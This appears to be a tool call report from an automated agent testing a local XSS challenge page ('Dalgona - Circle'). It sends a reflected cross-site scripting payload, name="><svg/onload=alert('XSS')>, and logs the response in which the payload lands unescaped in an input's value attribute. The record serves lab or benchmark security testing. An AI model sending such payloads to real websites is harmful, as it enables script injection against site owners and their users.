# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: svg_onload_xss_payload_test
- **Call ID**: 3JCwjwiZmBmPiuWCJEJBQGLbo45

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: onload
method: GET
query-params: name="><svg/onload=alert('XSS')>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32847/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32847/page)
[info] request packet (227 bytes):
GET /page?name=%22%3E%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32847 is open
[info] dns: 100ns, connect: 203.286µs, server: 211.780903ms, total: 213.192222ms
[info] response: HTTP/1.0 200 OK (body size: 922)
[info] response packet [size:1077] saved to /home/djx/yakit-projects/temp/http-response-1626442062.txt
[info] response packet (1077 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 02:01:36 GMT
Content-Length: 922


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert('XSS')>">
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: onload
[info] keyword match:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert('XSS')>">
                                                                                                      ^~~~~~~              
  24 |                 </form>
  25 |             </div>
  26 |         </div>

``````````

## STDERR

(empty)
